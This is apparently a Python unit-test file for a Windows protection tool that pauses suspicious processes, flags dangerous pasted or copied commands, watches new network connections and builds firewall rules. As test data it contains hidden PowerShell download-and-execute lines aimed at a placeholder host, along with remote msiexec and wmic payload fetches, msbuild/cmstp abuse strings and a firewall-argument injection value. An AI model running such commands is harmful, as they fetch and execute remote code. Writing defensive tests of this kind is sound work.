"""Second wall, copy guard and firewall page. The stopped programs are harmless copies of Windows' own ping. No firewall rule is ever made here."""
import os, shutil, subprocess, sys, tempfile, threading, time, unittest
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
_tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True); os.environ["SECONDOPINION_HOME"] = _tmp.name
import psutil
from secondopinion import clipguard, config, engine, firstwall, netguard, paste, scanner, wall
firstwall.ask = lambda *a: None
PING = os.path.join(os.environ["SystemRoot"], "System32", "PING.EXE"); CMD = os.path.join(os.environ["SystemRoot"], "System32", "cmd.exe")
BAD = "iex (iwr http://example.invalid/a.ps1)"


class T(unittest.TestCase):
    def setUp(self):
        self.held, self.run = [], []
        self.w = wall.Wall(lambda p: scanner.scan_file(p), lambda: (25, 60), self.held.append)
    def tearDown(self):
        for h in self.held: h.stop()
        for p in self.run: p.kill()
    def start(self, args):
        p = subprocess.Popen(args, stdout=subprocess.DEVNULL, creationflags=subprocess.CREATE_NO_WINDOW); self.run.append(p); return p
    def copy(self, name):      # one changed byte breaks nothing but makes it an unsigned, unknown program
        f = os.path.join(tempfile.mkdtemp(dir=_tmp.name), name)
        with open(PING, "rb") as a, open(f, "wb") as b: b.write(a.read() + b"x")
        return f
    def state(self, p): return psutil.Process(p.pid).status()

    def test_normal_program_continues(self):
        p = self.start([self.copy("mytool.exe"), "-n", "20", "127.0.0.1"]); t = time.time()
        self.assertIsNone(self.w.look(p.pid)); self.assertLess(time.time() - t, 4); self.assertNotEqual(self.state(p), "stopped"); self.assertEqual(self.held, [])
    def test_dangerous_program_is_paused_stopped_or_allowed(self):
        exe = self.copy("invoice.pdf.exe")
        self.w.check = lambda path: self.danger(path)
        p = self.start([exe, "-n", "30", "127.0.0.1"]); h = self.w.look(p.pid)
        self.assertTrue(h and h.paused); self.assertEqual(self.state(p), "stopped")
        self.assertTrue(h.stop()); p.wait(5); self.held.clear()
        p = self.start([exe, "-n", "30", "127.0.0.1"]); h = self.w.look(p.pid); self.w.allow(h); self.held.clear()
        self.assertNotEqual(self.state(p), "stopped"); self.assertIsNone(self.w.look(p.pid))
    def danger(self, path):
        r = scanner.scan_file(path); r.add("test", 100, "Test"); return r
    def test_command_lines(self):
        p = self.start(f'"{CMD}" /c ping -n 30 127.0.0.1 >nul & rem powershell -w hidden {BAD}'); h = self.w.look(p.pid)
        self.assertTrue(h and h.paused); self.assertIn("example.invalid", h.report.note); h.stop(); self.held.clear()
        p = self.start(f'"{CMD}" /c ping -n 20 127.0.0.1 >nul'); self.assertIsNone(self.w.look(p.pid)); self.assertNotEqual(self.state(p), "stopped")
    def test_quoted_address(self):
        r = wall.judge(CMD, ["cmd.exe", "/c", 'wmic os get /format:"http://example.invalid/a.xsl"'], scanner.scan_file, (25, 60)); self.assertTrue(r)
    def test_round_14(self):
        for c in (r"msiexec.exe /q \\example.invalid\share\a.msi", r"msiexec.exe /q /x \\example.invalid\share\a.msi", r"powershell -c (gc C:\temp\a.txt).Replace('X','Z') | iex"):
            self.assertEqual(paste.check(c)[0].level, "high", c)
        for c in (r"msbuild.exe C:\temp\p.xml /nologo", r"cmstp.exe /s C:\temp\p.inf"): self.assertEqual(paste.check(c)[0].level, "medium", c)
        for c in (r"msiexec /i C:\Users\me\Downloads\node.msi /qn", "msbuild MyApp.sln /t:Build", "(gc a.txt).Replace('a','b') | Set-Content b.txt", r"dotnet msbuild src\app.csproj"):
            self.assertEqual(paste.check(c)[0].level, "low", c)
    def test_script_behind_a_command(self):
        f = os.path.join(tempfile.mkdtemp(dir=_tmp.name), "my game.bat")
        with open(f, "w") as x: x.write(f"ping -n 30 127.0.0.1 >nul\nexit\npowershell -w hidden {BAD}\n")
        p = self.start([CMD, "/c", f]); h = self.w.look(p.pid); self.assertTrue(h and h.paused); self.assertEqual(h.report.path.lower(), f.lower())
    def test_whole_loop(self):
        stop = threading.Event(); threading.Thread(target=self.w.run, args=(stop,), daemon=True).start(); time.sleep(.6); t = time.time()
        p = self.start(f'"{CMD}" /c ping -n 30 127.0.0.1 >nul & rem powershell -w hidden {BAD}')
        while not self.held and time.time() - t < 5: time.sleep(.02)
        stop.set(); self.assertTrue(self.held); print(f"paused after {time.time() - t:.2f}s"); self.assertEqual(self.state(p), "stopped")
    def test_slow_check_does_not_freeze(self):
        self.w.patience = .5; done = threading.Event()
        self.w.check = lambda p: (done.wait(3), scanner.scan_file(p))[1]
        p = self.start([self.copy("big.exe"), "-n", "20", "127.0.0.1"]); threading.Thread(target=self.w.look, args=(p.pid,)).start()
        time.sleep(.3); self.assertEqual(self.state(p), "stopped"); time.sleep(.6); self.assertNotEqual(self.state(p), "stopped"); done.set()
    def test_broken_check_does_not_freeze(self):
        def boom(p): raise OSError("x")
        self.w.check = boom; p = self.start([self.copy("x.exe"), "-n", "20", "127.0.0.1"]); self.w.look(p.pid); self.assertNotEqual(self.state(p), "stopped")
    def test_signed_is_not_kept_waiting(self):
        go = threading.Event(); self.w.check = lambda p: (go.wait(3), scanner.scan_file(p))[1]; self.w.check_publisher = lambda e: "CN=Someone"
        p = self.start([self.copy("signed.exe"), "-n", "20", "127.0.0.1"]); threading.Thread(target=self.w.look, args=(p.pid,)).start()
        time.sleep(.3); self.assertNotEqual(self.state(p), "stopped"); go.set()
    def test_never_pauses_itself(self): self.assertIsNone(self.w.look(os.getpid())); self.assertIsNone(self.w.look(os.getppid()))
    def test_protected(self):
        self.assertTrue(wall.protected(CMD)); self.assertFalse(wall.protected(self.copy("a.exe"))); self.assertFalse(wall.protected(r"C:\Windows\Temp\a.exe")); self.assertFalse(wall.protected(r"C:\Windows.evil\a.exe"))
    def test_quit_stops_paused(self):
        e = engine.Engine(dict(config.DEFAULTS, ai=False)); p = self.start([self.copy("y.exe"), "-n", "30", "127.0.0.1"])
        q = psutil.Process(p.pid); q.suspend(); e.held.append(wall.Held(q, scanner.scan_file(q.exe()), True)); e.close_held(); self.assertIsNotNone(p.wait(5))

    def test_copy_guard(self):
        got, ignored = [], []
        g = clipguard.CopyGuard(lambda t: paste.check(t)[0], lambda *a: got.append(a), lambda: ignored)
        for t in ("hello", "git clone https://github.com/a/b", "npm install", "My password is iex", ""): self.assertIsNone(g.look((t, "a.com")), t)
        bad = "powershell -w hidden " + BAD; g.look((bad, "site.example")); self.assertEqual(got[0][1], "site.example")
        ignored.append(clipguard.mark(bad)); self.assertIsNone(g.look((" " + bad + "\n", ""))); self.assertIsNone(g.look(None))
    def test_new_online_programs(self):
        now = {r"C:\a\old.exe": {(1, "1.1.1.1", 443, "ESTABLISHED")}}; blocks = {}; names = {"signed.exe": "Someone"}
        n = netguard.NetWatch(None if config._save("online.json", None) else None, lambda: now, lambda p: names.get(os.path.basename(p), ""), lambda: blocks); n.first, n.seen = True, {}
        self.assertEqual(n.step(), []); now = dict(now, **{r"C:\a\new.exe": {(2, "1.1.1.1", 443, "SYN_SENT")}, r"C:\a\signed.exe": {(3, "1.1.1.1", 443, "ESTABLISHED")}})
        self.assertEqual(n.step(), [("new", r"C:\a\new.exe")]); self.assertEqual(n.step(), [])
        blocks = {r"c:\a\old.exe": "x"}; self.assertEqual(n.step(), [])      # a connection from before the block is no proof
        now = {r"C:\a\old.exe": {(9, "1.1.1.1", 443, "SYN_SENT")}}; self.assertEqual(n.step(), [])      # only trying
        now = {r"C:\a\old.exe": {(9, "1.1.1.1", 443, "ESTABLISHED")}}; self.assertEqual(n.step(), [("leak", r"C:\a\old.exe")]); self.assertEqual(n.step(), [])
    def test_firewall_commands(self):
        d = tempfile.mkdtemp(dir=_tmp.name); f = os.path.join(d, "a & b %PATH% name=x.exe"); open(f, "w").close()
        a = netguard.block_args(f); self.assertEqual(a.count('"'), 4); self.assertIn(f'program="{f}"', a); self.assertIn(netguard.rule_name(f), netguard.unblock_args(f))
        for bad in ('C:\\a" action=allow', d, os.path.join(d, "missing.exe")): self.assertRaises(ValueError, netguard.block_args, bad)
        self.assertEqual(netguard.rule_name(f), netguard.rule_name(f.upper())); self.assertFalse(netguard.panic_on())


if __name__ == "__main__": unittest.main()
